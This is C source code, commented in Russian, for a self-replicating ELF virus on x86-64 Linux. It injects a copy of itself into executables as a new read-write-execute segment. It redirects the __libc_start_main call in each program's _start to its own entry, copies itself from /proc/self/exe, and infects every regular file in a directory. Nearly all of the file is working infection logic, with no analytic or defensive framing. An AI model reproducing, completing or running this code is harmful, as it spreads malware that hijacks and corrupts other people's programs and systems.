/*
 * virus.c — ELF-инфектор (freestanding) + заражение каталога.
 *
 * Два режима сборки:
 *   -DV_BLOB  — код внутри донорского блоба; donor = собственный образ
 *               из /proc/self/exe (последний RWE-сегмент с магической
 *               p_paddr). Этот же объект линкуется в утилиту (тогда
 *               donor встроен в неё из blob.bin).
 *   -DV_EMBED — утилита `virus`: donor = blob.bin, зашитый линкером
 *               (символы _binary_blob_bin_* + константы из blob_desc.c).
 *
 * Инфекция одного файла (v_infect_file_donor):
 *   1. Считать ELF64 (ET_EXEC/ET_DYN, x86-64). Проверки границ на каждом шаге.
 *   2. Пропуск, если уже заражён (есть PT_LOAD с p_paddr == V_MAGIC).
 *   3. Найти GOT-запись __libc_start_main: перебрать SHT_RELA, взять
 *      r_offset у GLOB_DAT/JUMP_SLOT записи с именем "__libc_start_main"
 *      (точно, не эвристика по диапазону адресов).
 *   4. Найти в исполняемых секциях `ff 15 <disp32>`, у которого
 *      rip+disp32 == этот GOT (единственный такой вызов — в _start).
 *   5. Дописать donor-блоб как новый PT_LOAD (RWE, p_paddr=V_MAGIC) по
 *      page-выровненному смещению; vaddr = bias + offset (конгруэнтность
 *      страниц сохраняется, т.к. bias кратен 0x1000 у ET_EXEC).
 *   6. Скопировать таблицу program headers в конец файла, добавить запись
 *      о новом сегменте, обновить e_phoff/e_phnum (e_shoff не трогаем —
 *      секции остаются валидными, payload живёт только в сегментах).
 *   7. Прописать в слот v_blob_config GOT-адрес __libc_start_main.
 *   8. Заменить 6 байт call на `e8 <rel32> 90` -> call v_entry.
 *   9. Атомарно-недружественно (как и положено вирусу) перезаписать файл.
 */
#include "vlib.h"

/* ---- константы ELF ---- */
#define V_ET_EXEC   2
#define V_ET_DYN    3
#define V_EM_X86_64 0x3e
#define V_PT_LOAD   1
#define V_PF_X      1
#define V_SHT_RELA  4
#define V_SHT_DYNSYM 11
#define V_SHT_STRTAB 3
#define V_SHT_PROGBITS 1
#define V_SHT_NOBITS 8
#define V_SHF_EXECINSTR 0x4
#define V_R_GLOB_DAT 6
#define V_R_JUMP_SLOT 7

#define V_MAX_FILE   (1UL << 26)   /* 64 МБ — отсекаем огромные файлы */
#define V_MAX_PHDRS  64
#define V_MAX_SHDRS  256

/* магическая p_paddr заражённого сегмента (байты "VIRUS") */
#define V_MAGIC 0x5355524956UL

typedef struct {
    v_u8  e_ident[16];
    v_u16 e_type, e_machine;
    v_u32 e_version;
    v_u64 e_entry, e_phoff, e_shoff;
    v_u32 e_flags;
    v_u16 e_ehsize, e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx;
} V_Ehdr;

typedef struct {
    v_u32 p_type, p_flags;
    v_u64 p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_align;
} V_Phdr;

typedef struct {
    v_u32 sh_name, sh_type;
    v_u64 sh_flags, sh_addr, sh_offset, sh_size;
    v_u32 sh_link, sh_info;
    v_u64 sh_addralign, sh_entsize;
} V_Shdr;

typedef struct { v_u64 r_offset, r_info; v_i64 r_addend; } V_Rela;
typedef struct { v_u32 st_name, st_info; v_u8 st_other; v_u16 st_shndx; v_u64 st_value, st_size; } V_Sym;

/* ---- примитивы чтения ---- */
static v_u16 rd16(const v_u8 *p) { return (v_u16)(p[0] | (p[1] << 8)); }
static v_u32 rd32(const v_u8 *p) { return (v_u32)p[0] | ((v_u32)p[1] << 8) | ((v_u32)p[2] << 16) | ((v_u32)p[3] << 24); }
static v_u64 rd64(const v_u8 *p) { return (v_u64)rd32(p) | ((v_u64)rd32(p + 4) << 32); }
static void  wr32(v_u8 *p, v_u32 v) { p[0] = v & 0xff; p[1] = (v >> 8) & 0xff; p[2] = (v >> 16) & 0xff; p[3] = (v >> 24) & 0xff; }
static void  wr64(v_u8 *p, v_u64 v) { wr32(p, (v_u32)v); wr32(p + 4, (v_u32)(v >> 32)); }

static void ehdr_from(V_Ehdr *e, const v_u8 *p)
{
    v_memcpy(e->e_ident, p, 16);
    e->e_type = rd16(p + 16);  e->e_machine = rd16(p + 18);
    e->e_version = rd32(p + 20);
    e->e_entry = rd64(p + 24); e->e_phoff = rd64(p + 32); e->e_shoff = rd64(p + 40);
    e->e_flags = rd32(p + 48);
    e->e_ehsize = rd16(p + 52); e->e_phentsize = rd16(p + 54); e->e_phnum = rd16(p + 56);
    e->e_shentsize = rd16(p + 58); e->e_shnum = rd16(p + 60); e->e_shstrndx = rd16(p + 62);
}
static void phdr_from(V_Phdr *ph, const v_u8 *p)
{
    ph->p_type = rd32(p); ph->p_flags = rd32(p + 4);
    ph->p_offset = rd64(p + 8); ph->p_vaddr = rd64(p + 16); ph->p_paddr = rd64(p + 24);
    ph->p_filesz = rd64(p + 32); ph->p_memsz = rd64(p + 40); ph->p_align = rd64(p + 48);
}
static void phdr_to(v_u8 *p, const V_Phdr *ph)
{
    wr32(p, ph->p_type); wr32(p + 4, ph->p_flags);
    wr64(p + 8, ph->p_offset); wr64(p + 16, ph->p_vaddr); wr64(p + 24, ph->p_paddr);
    wr64(p + 32, ph->p_filesz); wr64(p + 40, ph->p_memsz); wr64(p + 48, ph->p_align);
}
static void shdr_from(V_Shdr *s, const v_u8 *p)
{
    s->sh_name = rd32(p); s->sh_type = rd32(p + 4);
    s->sh_flags = rd64(p + 8); s->sh_addr = rd64(p + 16);
    s->sh_offset = rd64(p + 24); s->sh_size = rd64(p + 32);
    s->sh_link = rd32(p + 40); s->sh_info = rd32(p + 44);
    s->sh_addralign = rd64(p + 48); s->sh_entsize = rd64(p + 56);
}

/* ---- чтение файла целиком в анонимный mmap ---- */
static v_u8 *read_all(const char *path, v_u64 *len_out)
{
    v_i64 fd = v_open(path, V_O_RDONLY, 0);
    if (fd < 0) return (void *)0;
    v_u8 *buf = v_mmap(V_MAX_FILE);
    if ((v_i64)buf < 0) { v_close(fd); return (void *)0; }
    v_u64 total = 0;
    for (;;) {
        v_i64 r = v_read(fd, buf + total, V_MAX_FILE - total);
        if (r <= 0) break;
        total += (v_u64)r;
        if (total >= V_MAX_FILE) { total = 0; break; } /* переполнение — отказ */
    }
    v_close(fd);
    if (!total) { v_munmap(buf, V_MAX_FILE); return (void *)0; }
    *len_out = total;
    return buf;
}

static int write_all(const char *path, const v_u8 *buf, v_u64 len)
{
    v_i64 fd = v_open(path, V_O_WRONLY | V_O_CREAT | V_O_TRUNC, 0755);
    if (fd < 0) return 0;
    v_u64 off = 0;
    while (off < len) {
        v_i64 w = v_write(fd, buf + off, len - off);
        if (w <= 0) { v_close(fd); return 0; }
        off += (v_u64)w;
    }
    v_close(fd);
    return 1;
}

/*
 * Ядро инфекции.
 * Возвращает: 1 — заражён, 2 — не подходит/уже заражён, 0 — ошибка.
 */
int v_infect_file_donor(const char *path,
                        const v_u8 *donor, v_u64 donor_len,
                        v_u64 donor_memsz,
                        v_u64 entry_off, v_u64 config_off)
{
    v_u64 flen = 0;
    v_u8 *in = read_all(path, &flen);
    if (!in) return 0;

    int rc = 0;
    V_Ehdr eh;
    V_Phdr ph[V_MAX_PHDRS];
    V_Shdr sh[V_MAX_SHDRS];
    int nph = 0, nsh = 0;

    if (flen < 64) goto done;
    ehdr_from(&eh, in);
    if (v_memcmp(eh.e_ident, "\x7f" "ELF", 4) != 0) goto done;
    if (eh.e_ident[4] != 2 || eh.e_ident[5] != 1) goto done;
    if (eh.e_machine != V_EM_X86_64) goto done;
    if (eh.e_type != V_ET_EXEC && eh.e_type != V_ET_DYN) goto done;
    if (eh.e_phentsize != 56 || eh.e_shentsize != 64) goto done;
    if (eh.e_phnum == 0 || eh.e_phnum > V_MAX_PHDRS) goto done;
    if (eh.e_shnum == 0 || eh.e_shnum > V_MAX_SHDRS) goto done;
    if (eh.e_phoff + (v_u64)eh.e_phnum * 56 > flen) goto done;
    if (eh.e_shoff + (v_u64)eh.e_shnum * 64 > flen) goto done;

    for (int i = 0; i < eh.e_phnum; i++) phdr_from(&ph[i], in + eh.e_phoff + (v_u64)i * 56);
    for (int i = 0; i < eh.e_shnum; i++) shdr_from(&sh[i], in + eh.e_shoff + (v_u64)i * 64);
    nph = eh.e_phnum; nsh = eh.e_shnum;

    /* --- уже заражён? --- */
    for (int i = 0; i < nph; i++)
        if (ph[i].p_paddr == V_MAGIC) { rc = 2; goto done; }

    /* --- GOT __libc_start_main: ищем точную rela-запись --- */
    v_u64 want_got = 0;
    int dynsym_idx = -1;
    for (int i = 0; i < nsh; i++)
        if (sh[i].sh_type == V_SHT_DYNSYM) { dynsym_idx = i; break; }
    if (dynsym_idx < 0 || sh[dynsym_idx].sh_link >= (v_u32)nsh) goto done;
    {
        const v_u8 *symtab = in + sh[dynsym_idx].sh_offset;
        const v_u8 *strtab = in + sh[sh[dynsym_idx].sh_link].sh_offset;
        v_u64 symcnt = sh[dynsym_idx].sh_size / 24;
        for (int i = 0; i < nsh && !want_got; i++) {
            if (sh[i].sh_type != V_SHT_RELA || sh[i].sh_link != (v_u32)dynsym_idx) continue;
            if (sh[i].sh_offset + sh[i].sh_size > flen) continue;
            v_u64 cnt = sh[i].sh_size / 24;
            for (v_u64 j = 0; j < cnt; j++) {
                const v_u8 *rp = in + sh[i].sh_offset + j * 24;
                v_u64 info = rd64(rp + 8);
                v_u32 type = (v_u32)(info & 0xffffffff);
                v_u64 symidx = info >> 32;
                if ((type != V_R_GLOB_DAT && type != V_R_JUMP_SLOT) || symidx >= symcnt)
                    continue;
                const v_u8 *sp = symtab + symidx * 24;
                v_u64 noff = rd32(sp);
                if (noff >= sh[sh[dynsym_idx].sh_link].sh_size) continue;
                if (v_strcmp((const char *)(strtab + noff), "__libc_start_main") == 0) {
                    want_got = rd64(rp);
                    break;
                }
            }
        }
    }
    if (!want_got) { rc = 2; goto done; }

    /* --- call *[rip+disp32] на этот GOT в исполняемых секциях --- */
    v_u64 call_off = 0, call_vaddr = 0;
    for (int i = 0; i < nsh; i++) {
        if (sh[i].sh_type != V_SHT_PROGBITS || !(sh[i].sh_flags & V_SHF_EXECINSTR)) continue;
        if (sh[i].sh_offset + sh[i].sh_size > flen) continue;
        for (v_u64 k = 0; k + 6 <= sh[i].sh_size; k++) {
            const v_u8 *p = in + sh[i].sh_offset + k;
            if (p[0] == 0xff && p[1] == 0x15) {
                v_u64 rip = sh[i].sh_addr + k + 6;
                v_u64 got = rip + (v_i64)rd32(p + 2);
                if (got == want_got) {
                    call_off = sh[i].sh_offset + k;
                    call_vaddr = sh[i].sh_addr + k;
                    goto found_call;
                }
            }
        }
    }
    rc = 2; goto done;
found_call:;

    /* --- bias первого LOAD и раскладка нового сегмента --- */
    v_u64 bias = ph[0].p_vaddr - ph[0].p_offset;
    v_u64 new_off = (flen + 0xfff) & ~0xfffUL;
    v_u64 new_vaddr = bias + new_off;
    v_u64 entry_vaddr = new_vaddr + entry_off;
    v_i64 rel32 = (v_i64)(entry_vaddr - (call_vaddr + 5));
    v_u64 new_phoff = (new_off + donor_len + 7) & ~7UL;
    v_u64 out_len = new_phoff + (v_u64)(nph + 1) * 56;

    v_u8 *out = v_mmap(out_len);
    if ((v_i64)out < 0) goto done;

    v_memcpy(out, in, flen);
    v_memcpy(out + new_off, donor, donor_len);
    /* конфиг-слот: GOT __libc_start_main этого хоста */
    wr64(out + new_off + config_off, want_got);
    /* новая таблица phdr: старые + наш сегмент */
    v_memcpy(out + new_phoff, in + eh.e_phoff, (v_u64)nph * 56);
    {
        V_Phdr np;
        np.p_type = V_PT_LOAD;
        np.p_flags = 7;                 /* RWE */
        np.p_offset = new_off;
        np.p_vaddr = new_vaddr;
        np.p_paddr = V_MAGIC;
        np.p_filesz = donor_len;
        np.p_memsz = donor_len > donor_memsz ? donor_len : donor_memsz;
        np.p_align = 0x1000;
        phdr_to(out + new_phoff + (v_u64)nph * 56, &np);
    }
    /* ehdr: новая таблица phdr */
    wr64(out + 32, new_phoff);
    out[56] = (v_u8)(nph + 1);          /* e_phnum */
    out[57] = 0;
    /* патч вызова: e8 <rel32> 90 */
    out[call_off] = 0xe8;
    wr32(out + call_off + 1, (v_u32)rel32);
    out[call_off + 5] = 0x90;

    if (!write_all(path, out, out_len)) { v_munmap(out, out_len); goto done; }
    v_munmap(out, out_len);
    rc = 1;

done:
    v_munmap(in, V_MAX_FILE);
    (void)nsh;
    return rc;
}

/* ===================== donor ===================== */

#ifdef V_BLOB

extern char v_blob_start[], v_blob_end[], v_entry[], v_blob_config[];

static const v_u8 *self_donor(v_u64 *len, v_u64 *memsz, v_u64 *eoff, v_u64 *coff)
{
    static const v_u8 *d; static v_u64 dl, dm, de, dc, tried;
    if (tried) goto out;
    tried = 1;
    v_u64 flen = 0;
    v_u8 *img = read_all("/proc/self/exe", &flen);
    if (!img) goto out;
    V_Ehdr eh; ehdr_from(&eh, img);
    if (flen >= 64 && eh.e_phoff + (v_u64)eh.e_phnum * 56 <= flen) {
        for (int i = (int)eh.e_phnum - 1; i >= 0; i--) {
            V_Phdr p; phdr_from(&p, img + eh.e_phoff + (v_u64)i * 56);
            if (p.p_type == V_PT_LOAD && (p.p_flags & V_PF_X) && p.p_paddr == V_MAGIC
                && p.p_offset + p.p_filesz <= flen) {
                d = img + p.p_offset;
                dl = p.p_filesz;
                dm = (v_u64)v_blob_end - (v_u64)v_blob_start;
                de = (v_u64)v_entry - (v_u64)v_blob_start;
                dc = (v_u64)v_blob_config - (v_u64)v_blob_start;
                break;
            }
        }
    }
out:
    *len = dl; *memsz = dm; *eoff = de; *coff = dc;
    return d;
}

#else /* V_EMBED: утилита; donor встроен линкером */

extern const v_u8 _binary_blob_bin_start[], _binary_blob_bin_end[];
extern const v_u64 V_ENTRY_OFF, V_CONFIG_OFF, V_MEMSZ;

static const v_u8 *self_donor(v_u64 *len, v_u64 *memsz, v_u64 *eoff, v_u64 *coff)
{
    *len = (v_u64)(_binary_blob_bin_end - _binary_blob_bin_start);
    *memsz = V_MEMSZ;
    *eoff = V_ENTRY_OFF;
    *coff = V_CONFIG_OFF;
    return _binary_blob_bin_start;
}

#endif /* V_BLOB */

static int infect_auto(const char *path)
{
    v_u64 len, memsz, eoff, coff;
    const v_u8 *d = self_donor(&len, &memsz, &eoff, &coff);
    if (!d) return 0;
    return v_infect_file_donor(path, d, len, memsz, eoff, coff);
}

/* ---- заражение каталога (getdents64) ---- */
int v_infect_dir(const char *dir)
{
    v_i64 fdd = v_opendir(dir);
    if (fdd < 0) return -1;
    int count = 0;
    v_u8 buf[65536];
    for (;;) {
        v_i64 n = v_getdents64(fdd, buf, sizeof buf);
        if (n <= 0) break;
        for (v_i64 bpos = 0; bpos < n;) {
            v_u8 *de = buf + bpos;
            v_u16 reclen = rd16(de + 16);
            v_u8 dtype = de[reclen - 1];
            const char *name = (const char *)(de + 19);
            if (!reclen) break;
            bpos += reclen;
            if (dtype != 8 /*DT_REG*/ || name[0] == '.') continue;
            /* dir + "/" + name */
            char path[4608];
            v_u64 dl = v_strlen(dir), nl = v_strlen(name);
            if (dl + 1 + nl + 1 > sizeof path) continue;
            v_memcpy(path, dir, dl);
            path[dl] = '/';
            v_memcpy(path + dl + 1, name, nl + 1);
            if (infect_auto(path) == 1) count++;
        }
    }
    v_close(fdd);
    return count;
}

int v_infect_file(const char *path)
{
    return infect_auto(path);
}
